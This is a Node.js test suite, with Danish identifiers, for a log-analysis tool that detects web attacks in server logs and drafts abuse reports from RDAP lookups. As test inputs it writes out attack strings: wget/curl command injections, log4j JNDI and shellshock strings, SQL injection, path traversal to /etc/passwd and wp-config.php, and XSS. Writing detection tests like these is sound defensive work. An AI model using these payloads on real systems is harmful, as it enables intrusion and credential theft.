// node test-angreb-tjek.mjs - logikken bag /tools/attack-tracer (30/12-2026). Alle logge er opdigtede.
import assert from 'node:assert';
import { findSlags, doemSvar, delSti, tjekAngreb, visTid, SLAGS } from './src/lib/angreb-tjek.mjs';
import { laesRdap, slaaEjerOp, lavKlage } from './src/lib/ip-ejer.mjs';
import { laesListe } from './hent-torliste.mjs';
import { lavLaeser } from './src/lib/robot-tjek.mjs';

let n = 0, fejl = 0;
const er = (navn, faktisk, forventet) => { n++; try { assert.deepStrictEqual(faktisk, forventet); } catch { fejl++; console.log(`FEJL ${navn}\n  fik       ${JSON.stringify(faktisk)}\n  forventet ${JSON.stringify(forventet)}`); } };

const LISTER = { gptbot: { dato: '2026-12-01', praefikser: ['20.0.0.0/24'] }, google: { dato: '2026-12-01', praefikser: ['66.249.64.0/27'] }, cloudflare: { dato: null, hentet: '2026-12-01', praefikser: ['104.16.0.0/13'] } };
const linje = (ip, anmodning, status, ua = 'Mozilla/5.0', kl = '03:12:07') => `${ip} - - [29/Dec/2026:${kl} +0000] "${anmodning}" ${status} 412 "-" "${ua}"`;
const tjek = (...l) => tjekAngreb(l.flat().join('\n'), LISTER);
const gentag = (antal, f) => Array.from({ length: antal }, (_, i) => f(i));

// ---------- Slags ----------
for (const [sti, slags] of [
  ['/.env', 'hemmelig'], ['/.env.production', 'hemmelig'], ['/api/.env', 'hemmelig'], ['/prod.env', 'hemmelig'], ['/%2eenv', 'hemmelig'], ['/%252eenv', 'hemmelig'], ['//.env', 'hemmelig'], ['/.git/config', 'hemmelig'], ['/.aws/credentials', 'hemmelig'], ['/wp-config.php.bak', 'hemmelig'], ['/wp-config.php~', 'hemmelig'], ['https://eksempel.dk/.env', 'hemmelig'], ['/.env?x=1', 'hemmelig'],
  ['/backup.zip', 'kopi'], ['/db.sql', 'kopi'], ['/old/site.sql.gz', 'kopi'], ['/www.tar.gz', 'kopi'],
  ['/wp-content/uploads/2026/x.php', 'bagdoer'], ['/c99.php', 'bagdoer'], ['/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 'phpunit'], ['/.well-known/a.php', 'bagdoer'],
  ['/?x=${jndi:ldap://a/b}', 'kode'], ['/index.php?s=/index/\\think\\app/invokefunction', 'kode'], ['/x?cmd=;wget%20http://a/b', 'kode'], ['/cgi-bin/.%2e/.%2e/bin/sh', 'kode'],
  ['/?f=../../../../etc/passwd', 'filer'], ['/..%2f..%2f..%2fetc/passwd', 'filer'], ['/?f=%252e%252e%252f%252e%252e%252fx', 'filer'],
  ['/item?id=1+UNION+SELECT+1,2', 'sql'], ['/item?id=1/**/union/**/select/**/1', 'sql'], ["/item?id=1'%20or%20'1'='1", 'sql'], ['/item?id=1+and+1=1', 'sql'], ['/item?id=sleep(5)', 'sql'], ['/item?id=-1+union+select+user,pass+from+users', 'sql'], ['/..;/manager/html', 'filer'],
  ['/?q=<script>alert(1)</script>', 'script'], ['/?q=%3Csvg/onload=alert(1)%3E', 'script'],
  ['/wp-admin/setup-config.php', 'opsaetning'], ['/phpmyadmin/', 'system'],
]) er('slags ' + sti, findSlags(sti, '', '404'), slags);
er('eget WordPress er ikke et angreb', [findSlags('/wp-login.php', '', '200'), findSlags('/wp-admin/', '', '302'), findSlags('/wp-json/wp/v2/users', '', '200')], [null, null, null]);
er('WordPress, der ikke er der', [findSlags('/wp-login.php', '', '404'), findSlags('/blog/wp-includes/wlwmanifest.xml', '', '404')], ['system', 'system']);
er('åben phpMyAdmin nævnes', findSlags('/phpmyadmin/index.php', '', '200'), 'system');
er('scanner i navnet', [findSlags('/', 'sqlmap/1.7 (http://sqlmap.org)', '200'), findSlags('/', 'https://example.com/what-is-nikto', '200')], ['scanner', null]);
er('log4j og shellshock i navnet', [findSlags('/', '${jndi:ldap://x}', '200'), findSlags('/', '() { :; }; /bin/bash -c id', '200')], ['kode', 'kode']);
// Almindelige adresser må aldrig give alarm
for (const s of ['/', '/about.php', '/info/', '/images/thumb.php', '/css/style.php', '/js/minicart.php', '/download/wordpress.zip', '/latest.zip', '/data.zip', '/sdk', '/vpn/', '/blog/what-is-wp-login.php-explained', '/environment', '/tools/ai-bot-verifier/', '/.well-known/security.txt', '/.well-known/acme-challenge/abc', '/search?q=credit+union+select+committee', '/search?q=sleep+better', '/a/../b', '/robots.txt', '/sitemap.xml', '/contact?name=O%27Connor', '/100%', '/blog/git/', '/shell-scripting/', '/video/how-to-use-nmap/', '/test.php', '/new.zip', '/page?sort=order+by+price'])
  er('ingen alarm ' + s, findSlags(s, 'Mozilla/5.0', '200'), null);
er('tom og mærkelig sti', [findSlags('', '', ''), findSlags('*', '', '200'), findSlags('/%', '', '200'), findSlags('/%ff%fe', '', '200')], [null, null, null, null]);
er('delSti', delSti('https://a.dk//x//y?q=1+2'), { sti: '/x/y', spoerg: 'q=1 2' });

// ---------- Serverens svar ----------
er('domme', [['hemmelig', '200'], ['hemmelig', '206'], ['hemmelig', '304'], ['hemmelig', '204'], ['hemmelig', '301'], ['hemmelig', '404'], ['hemmelig', '403'], ['hemmelig', '500'], ['hemmelig', ''], ['sql', '200'], ['sql', '500'], ['sql', '403'], ['opsaetning', '200']].map(([a, b]) => doemSvar(a, b)),
  ['tjek', 'tjek', 'tjek', 'ukendt', 'ukendt', 'afvist', 'afvist', 'ukendt', 'ukendt', 'ukendt', 'ukendt', 'afvist', 'ukendt']);
er('alle slags har tekst til de domme, de kan få', Object.entries(SLAGS).filter(([k, s]) => !s.navn || !s.om || (k !== 'leder' && !s.ukendt)).map(([k]) => k), []);

// ---------- Formater ----------
const F = (t) => { const l = lavLaeser(); let r; for (const x of t.split('\n')) r = l(x); return [r.ip, r.metode, r.sti, r.status, !!r.tid]; };
const V = ['198.51.100.7', 'GET', '/.env', '200', true];
er('Apache/Nginx', F(linje('198.51.100.7', 'GET /.env HTTP/1.1', 200)), V);
er('domæne forrest', F('eksempel.dk:443 ' + linje('198.51.100.7', 'GET /.env HTTP/1.1', 200)), V);
er('IIS', F('#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\n2026-12-29 03:12:07 GET /.env - 198.51.100.7 Mozilla/5.0 200'), V);
er('IIS med spørgsmål', F('#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip sc-status\n2026-12-29 03:12:07 GET /a id=1 198.51.100.7 200')[2], '/a?id=1');
er('Cloudflare JSON', F('{"ClientIP":"198.51.100.7","ClientRequestMethod":"GET","ClientRequestURI":"/.env","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-29T03:12:07Z"}'), V);
er('Nginx JSON', F('{"time":"2026-12-29T03:12:07Z","remote_addr":"198.51.100.7","request":"GET /.env HTTP/1.1","status":"200"}'), V);
er('Elastic JSON', F('{"@timestamp":"2026-12-29T03:12:07Z","log":{"file":{"path":"/var/log/nginx/access.log"}},"source":{"ip":"198.51.100.7"},"url":{"original":"/.env"},"http":{"request":{"method":"GET"},"response":{"status_code":200}}}'), V);
er('Caddy JSON', F('{"ts":1798513927.5,"request":{"remote_ip":"198.51.100.7","method":"GET","uri":"/.env"},"status":200}'), V);
er('CSV', F('time,ip,method,path,status\n2026-12-29 03:12:07,198.51.100.7,GET,/.env,200'), V);
er('AWS lastfordeler', F('https 2026-12-29T03:12:07.123456Z app/x/1 198.51.100.7:2817 10.0.0.1:80 0.0 0.0 0.0 200 200 34 366 "GET https://a.dk:443/.env HTTP/1.1" "curl/8"'), ['198.51.100.7:2817', 'GET', 'https://a.dk:443/.env', '200', true]);
er('uden citater', F('198.51.100.7 GET /.env 404').slice(0, 4), ['198.51.100.7', 'GET', '/.env', '404']);
er('status kan ikke forfalskes i stien', F(linje('198.51.100.7', 'GET /.env\\" 404 1 \\" HTTP/1.1', 200))[3], '200');
er('for lang linje', F(`198.51.100.7 - - [29/Dec/2026:03:12:07 +0000] "GET /.env?${'a'.repeat(9000)} HTTP/1.1" 200 1 "-" "x"`).slice(0, 2), ['198.51.100.7', 'GET']);
er('flere besøg i pænt JSON', tjek(JSON.stringify([{ ip: '198.51.100.7', method: 'GET', path: '/.env', status: 200 }, { ip: '198.51.100.8', method: 'GET', path: '/.env', status: 404 }], null, 2)).tal.forsoeg, 2);

// ---------- Hele loggen ----------
let r = tjek(linje('203.0.113.24', 'GET /.env HTTP/1.1', 200), linje('203.0.113.24', 'GET /.env HTTP/1.1', 404), linje('198.51.100.7', 'GET /item?id=1+union+select+1 HTTP/1.1', 200), linje('198.51.100.9', 'GET / HTTP/1.1', 200));
er('tal', [r.tal.laest, r.tal.forsoeg, r.tal.tjek, r.tal.ukendt, r.tal.afvist, r.tal.adresser, r.tjekSteder], [4, 3, 1, 1, 1, 2, 1]);
er('det farligste først', [r.fund.map((f) => f.dom), r.adresser.map((a) => a.ip)], [['tjek', 'ukendt', 'afvist'], ['203.0.113.24', '198.51.100.7']]);
er('ejerens login er ikke gæt', tjek(gentag(3, () => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 200)), linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 302)).tal.forsoeg, 0);
r = tjek(gentag(20, () => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 200)));
er('gæt på kode, afvist', [r.fund.length, r.fund[0].slags, r.fund[0].dom, r.fund[0].antal], [1, 'login', 'afvist', 20]);
r = tjek(gentag(20, () => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 200)), linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 302));
er('gæt, og så et skift', [r.fund[0].dom, r.fund[0].antal, r.tal.afvist, r.adresser[0].bevis.some((b) => b.status === '302')], ['tjek', 1, 20, true]);
er('alt sendes videre: kan ikke afgøres', tjek(gentag(20, () => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 302))).fund.map((f) => f.dom), ['ukendt']);
er('andet login', tjek(gentag(12, () => linje('198.51.100.7', 'POST /account/login HTTP/1.1', 401))).fund.map((f) => [f.slags, f.dom, f.antal]), [['login', 'afvist', 12]]);
er('få forsøg mod WordPress, der ikke er der', tjek(linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', 404)).fund.map((f) => [f.slags, f.dom]), [['system', 'afvist']]);
er('mange manglende sider', tjek(gentag(45, (i) => linje('198.51.100.7', `GET /x${i} HTTP/1.1`, 404))).fund.map((f) => [f.slags, f.antal]), [['leder', 45]]);
er('Googlebot med gamle links er ikke et angreb', tjek(gentag(45, (i) => linje('66.249.64.1', `GET /x${i} HTTP/1.1`, 404, 'Mozilla/5.0 (compatible; Googlebot/2.1)'))).tal.forsoeg, 0);
r = tjek(linje('104.16.0.5', 'GET /.env HTTP/1.1', 404), linje('10.0.0.5', 'GET /.env HTTP/1.1', 404));
er('proxy og privat mærkes', r.adresser.map((a) => [a.ip, a.cloudflare, a.privat]).sort(), [['10.0.0.5', false, true], ['104.16.0.5', true, false]]);
er('siger ja til alt', [tjek(['/.env', '/.git/config', '/db.sql', '/c99.php'].map((s) => linje('198.51.100.7', `GET ${s} HTTP/1.1`, 200))).sigerJaTilAlt, tjek(['/.env', '/.git/config', '/db.sql', '/c99.php'].map((s, i) => linje('198.51.100.7', `GET ${s} HTTP/1.1`, i ? 200 : 404))).sigerJaTilAlt], [true, false]);
r = tjek('198.51.100.7');
er('kun en adresse', [r.tal.laest, r.tal.medSti, r.adresser.map((a) => a.ip)], [1, 0, ['198.51.100.7']]);
er('ingenting', [tjek('').tal.laest, tjek('hej med dig').tal.laest], [0, 0]);
er('falsk Googlebot', tjek(linje('198.51.100.7', 'GET /.env HTTP/1.1', 404, 'Mozilla/5.0 (compatible; Googlebot/2.1)')).adresser[0].robot, { navn: 'Googlebot', firma: 'Google', status: 'falsk' });
er('tider', [visTid('1798513927.5'), visTid('1798513927500'), visTid('29/Dec/2026:03:12:07 +0000'), visTid('')], ['2026-12-29T03:12:07Z', '2026-12-29T03:12:07Z', '29/Dec/2026:03:12:07 +0000', '']);

// ---------- Ejer ----------
const vk = (fn, email, kind = 'org') => ['vcard', [['version', {}, 'text', '4.0'], ['fn', {}, 'text', fn], ['kind', {}, 'text', kind], ...(email ? [['email', {}, 'text', email]] : [])]];
const RDAP = { name: 'EX-NET', country: 'nl', startAddress: '203.0.113.0', endAddress: '203.0.113.255', entities: [{ handle: 'EX-MNT', roles: ['registrant'], vcardArray: vk('EX-MNT') }, { handle: 'ORG-1', roles: ['registrant'], vcardArray: vk('Example Hosting'), entities: [{ roles: ['abuse'], vcardArray: vk('Abuse', 'abuse@example.com') }] }] };
er('RDAP', laesRdap(RDAP), { ejer: 'Example Hosting', netnavn: 'EX-NET', land: 'NL', net: '203.0.113.0 - 203.0.113.255', abuse: 'abuse@example.com' });
er('menneskers navne vises ikke', laesRdap({ name: 'NET-1', entities: [{ roles: ['registrant'], vcardArray: vk('Ola Nordmann', '', 'individual') }] }).ejer, 'NET-1');
er('ingen klagemail gættes ikke', laesRdap({ name: 'N', entities: [{ roles: ['technical'], vcardArray: vk('T', 'tech@example.com') }] }).abuse, '');
er('ødelagt svar', [laesRdap(null), laesRdap({ entities: [null, { vcardArray: ['x', 'y'] }, { roles: 'abuse', vcardArray: [0, [['email', {}, 'text', 'a@b.dk\nBcc: x@y.dk']]] }] })].map((x) => x.abuse + x.ejer), ['', '']);
const fang = async (hent) => { try { return await slaaEjerOp('203.0.113.24', { hent, pause: 1 }); } catch (e) { return e.art; } };
er('fejl ved opslag', [await fang(async () => ({ status: 429 })), await fang(async () => ({ status: 404 })), await fang(async () => ({ status: 500, ok: false })), await fang(async () => { throw new Error(); }), await fang(async () => ({ status: 200, ok: true, json: async () => { throw new Error(); } }))], ['fejl', 'ukendt', 'fejl', 'fejl', 'fejl']);
let kaldt = '';
await slaaEjerOp('203.0.113.24', { hent: async (u) => { kaldt = u; return { status: 200, ok: true, json: async () => RDAP }; } });
let gange = 0, ventet = 0;
er('travlt register prøves igen', [(await slaaEjerOp('203.0.113.24', { pause: 1, venter: () => ventet++, hent: async () => { if (!gange++) throw new TypeError('Failed to fetch'); return { status: 200, ok: true, json: async () => RDAP }; } })).ejer, gange, ventet], ['Example Hosting', 2, 1]);
er('adressen, der spørges', kaldt, 'https://rdap.org/ip/203.0.113.24');

// ---------- Klage ----------
r = tjek(linje('203.0.113.24', 'GET /.env HTTP/1.1', 404), JSON.stringify({ ip: '203.0.113.24', method: 'GET', path: '/.env\nBcc: offer@example.com', status: 404 }));
const k = lavKlage(r.adresser[0], laesRdap(RDAP), visTid);
er('klagen', [k.startsWith('To: abuse@example.com\nSubject: Unwanted requests from 203.0.113.24\n'), k.includes('GET /.env\n'), /^Bcc:/m.test(k), /404/.test(k)], [true, true, false, false]);
er('klage uden mail', lavKlage(r.adresser[0], null, visTid).startsWith('To: [abuse address'), true);

// ---------- Tor-listen ----------
const adr = gentag(600, (i) => `198.51.${i >> 8}.${i & 255}`);
const kast = (f) => { try { f(); return 'ok'; } catch { return 'fejl'; } };
er('Tor-listen', [kast(() => laesListe(adr.join('\n'))), kast(() => laesListe(adr.slice(0, 9).join('\n'))), kast(() => laesListe('<html>' + adr.join('\n')))], ['ok', 'fejl', 'fejl']);

// ---------- Fart: hverken store logge eller ondsindede stier må fryse siden ----------
// ---------- Fund fra gennemgangen 30/12-2026 ----------
for (const s of ['/blog/powershell-tips/', '/tag/powershell/', '/wiki/cmd.exe', '/manual/en/function.call_user_func.php', '/category/javascript-eval()', '/search?q=wash+%26+curl+hair', '/search?q=/etc/hosts', '/?s=wp-config.php', '/blog/phpinfo/', '/upload/index.php?route=product/product&product_id=4', '/wp-content/uploads/2024/01/index.php']) er(`ingen alarm: ${s}`, findSlags(s, '', '200'), null);
for (const [s, st] of [['/wp-content/uploads/2019/old.jpg', '404'], ['/wp-admin/admin-ajax.php', '400'], ['/wp-json/wp/v2/users/me', '401']]) er(`WordPress' eget: ${s}`, findSlags(s, '', st), null);
for (const [s, k] of [['/x?a=1;wget http://203.0.113.5/a.sh', 'kode'], ['/x?a=`curl 203.0.113.5/a`', 'kode'], ['/x?c=system(id)', 'kode'], ['/scripts/..%255c../winnt/system32/cmd.exe?/c+dir', 'kode'], ['/wp-admin/admin-ajax.php?action=revslider_show_image&img=../wp-config.php', 'filer'], ['/dl.php?file=wp-config.php', 'filer'],
  ['/item?id=1+AND+4821%3D4821', 'sql'], ["/item?id=1'+or+'a'='a", 'sql'], ['/a.php?id=1/*!50000union*//*!50000select*/1,2,3', 'sql'], ['/a.php?id=1+/*!UNION*/+/*!SELECT*/+1,2', 'sql'], ['/a?id=1/*a*b*/union/*a*b*/select 1', 'sql'],
  ['/_profiler/phpinfo', 'hemmelig'], ['/containers/json', 'hemmelig'], ['/v2/_catalog', 'hemmelig'], ['/.git', 'hemmelig'], ['/.env/', 'hemmelig'], ['/.env%00', 'hemmelig'], ['/%20.env', 'hemmelig'], ['/.s3cfg', 'hemmelig'], ['/config/database.yml', 'hemmelig']]) er(`fundet med 200: ${s}`, findSlags(s, '', '200'), k);
for (const s of ['/SDK/webLanguage', '/+CSCOE+/logon.html', '/evox/about', '/actuator/health']) er(`afvist prøve: ${s}`, findSlags(s, '', '404'), 'system');
er('lang henvisning skjuler ikke navnet', findSlags('/', 'https://x.example/' + 'a'.repeat(5000) + '\n${jndi:ldap://x}', '200'), 'kode');
const kort = (r) => r.fund.map((f) => [f.slags, f.dom, f.antal]);
er('WordPress-side: egne 4xx er ikke forsøg', kort(tjek([linje('198.51.100.7', 'GET /wp-content/themes/a/style.css HTTP/1.1', 200), linje('198.51.100.7', 'GET /xmlrpc.php HTTP/1.1', 403)].join('\n'))), []);
er('ikke WordPress: 4xx er forsøg', kort(tjek(linje('198.51.100.7', 'GET /xmlrpc.php HTTP/1.1', 403))), [['system', 'afvist', 1]]);
er('få login med blandede svar', kort(tjek([403, 200, 302].map((s) => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', s)).join('\n'))), []);
er('samme manglende fil mange gange', kort(tjek(gentag(45, () => linje('198.51.100.7', 'GET /favicon.ico HTTP/1.1', 404)))), []);
er('samme manglende side mange gange', kort(tjek(gentag(45, () => linje('198.51.100.7', 'GET /old-feed HTTP/1.1', 404)))), []);
const spredt = tjek(gentag(300, (i) => linje(`198.51.100.${i % 60}`, 'POST /xmlrpc.php HTTP/1.1', 200)));
er('spredte login-forsøg', [spredt.spredtLogin?.antal, spredt.spredtLogin?.ip, spredt.tal.forsoeg], [300, 60, 0]);
er('mange 302 efter flere 200', tjek([...Array(12).fill(200), ...Array(4).fill(302)].map((s) => linje('198.51.100.7', 'POST /wp-login.php HTTP/1.1', s)).join('\n')).tal.tjek, 4);
er('serverens egen måling', [tjek(linje('127.0.0.1', 'GET /server-status?auto HTTP/1.1', 200)).tal.forsoeg, tjek(linje('198.51.100.7', 'GET /server-status HTTP/1.1', 200)).tal.tjek], [0, 1]);
er('nyeste linje øverst', (({ foerst, sidst }) => [foerst, sidst])(tjek('203.0.113.24 - - [29/Dec/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 1\n203.0.113.24 - - [29/Dec/2026:08:00:00 +0000] "GET /.env HTTP/1.1" 404 1').adresser[0]), ['29/Dec/2026:08:00:00 +0000', '29/Dec/2026:10:00:00 +0000']);
er('firmaets adresse uden robotnavn', tjek('66.249.64.1').adresser[0].firma, 'Google');
// Den besøgende skriver selv sine hoveder.
const caddy = (h, ip = '203.0.113.24') => tjek(JSON.stringify({ ts: 1767052800.5, request: { remote_ip: ip, method: 'GET', uri: '/.env', headers: { 'User-Agent': ['x'], ...h } }, status: 200 }));
for (const h of [{}, { Status: ['404'] }, { Request: ['GET /index.html HTTP/1.1'] }, { 'Cs-Uri-Stem': ['/index.html'] }, { 'True-Client-Ip': ['198.51.100.200'] }, { 'Cf-Connecting-Ip': ['198.51.100.200'] }]) er(`hoved ændrer intet: ${JSON.stringify(h)}`, (({ adresser, tal }) => [adresser[0].ip, tal.tjek])(caddy(h)), ['203.0.113.24', 1]);
er('hoved fra Cloudflare bruges', caddy({ 'Cf-Connecting-Ip': ['203.0.113.9'] }, '104.16.0.5').adresser[0].ip, '203.0.113.9');
const vhost = (sti, ua = 'Mozilla/5.0') => `www.example.com:443 203.0.113.24 - - [30/Dec/2026:10:00:00 +0000] "GET ${sti} HTTP/1.1" 200 90 "-" "${ua}"`;
er('sti og navn bliver ikke til overskrift', tjek([vhost('/?a,ip,b'), vhost('/', 'a,ip,b'), vhost('/.env')].join('\n')).tal.tjek, 1);
er('opdigtet henvisning', tjek('10.0.0.1 - - [30/Dec/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 200 90 "198.51.100.200" "Mozilla/5.0" "203.0.113.24"').adresser[0].ip, '203.0.113.24');
er('lang sti skjuler ikke svaret', tjek(linje('203.0.113.24', `GET /.env?${'a'.repeat(7990)} HTTP/1.1`, 200)).tal.tjek, 1);
er('Cloudflares metodenavn', tjek(JSON.stringify(Array.from({ length: 12 }, () => ({ clientIP: '198.51.100.7', clientRequestHTTPMethodName: 'POST', clientRequestPath: '/wp-login.php' })))).fund.map((f) => f.slags), ['login']);
er('Logstash', tjek(JSON.stringify({ clientip: '198.51.100.7', verb: 'GET', request: '/.env', response: '200' })).tal.tjek, 1);
er('tid i klagen er én linje', lavKlage({ ip: '1.1.1.1', forsoeg: 1, foerst: '2026\nTo: x@example.com', sidst: '2026', bevis: [] }, null, visTid).split('\n').filter((l) => /^To:/.test(l)).length, 1);

let t = performance.now();
tjek(gentag(50000, (i) => linje(`198.51.${i % 200}.${i % 250}`, `GET /side${i}?a=${i % 7 ? i : '../../etc/passwd'} HTTP/1.1`, i % 3 ? 200 : 404)));
const stor = Math.round(performance.now() - t);
let vaerst = [0, ''];
for (const [navn, b] of Object.entries({ prikker: '../', kommentar: '/*', procent: '%25', citat: "'or ", img: '<img ', skraa: '/a', union: 'union ', dollar: '${', mellem: ' ', x: '\\x2e', upload: '/uploads/', svg: '<svg/', punkt: '.env.', ord: 'a-', felt: '&a=b', felter: 'a=wp-config.ph&', op: '../a/a/', ens: ' and 1=2', wp: '/wp-content/a.', semi: ';wget a' })) {
  const sti = '/?' + b.repeat(8000 / b.length), sti2 = '/' + b.repeat(8000 / b.length);
  t = performance.now(); findSlags(sti, sti, '404'); findSlags(sti2, sti2, '404');
  const ms = performance.now() - t; if (ms > vaerst[0]) vaerst = [ms, navn];
}
console.log(`50.000 linjer: ${stor} ms. Værste sti: ${vaerst[1]} ${vaerst[0].toFixed(1)} ms`);
er('ondsindet sti under 100 ms', vaerst[0] < 100, true);

console.log(fejl ? `${fejl} FEJL af ${n}` : `alt OK (${n} test)`);
process.exit(fejl ? 1 : 0);
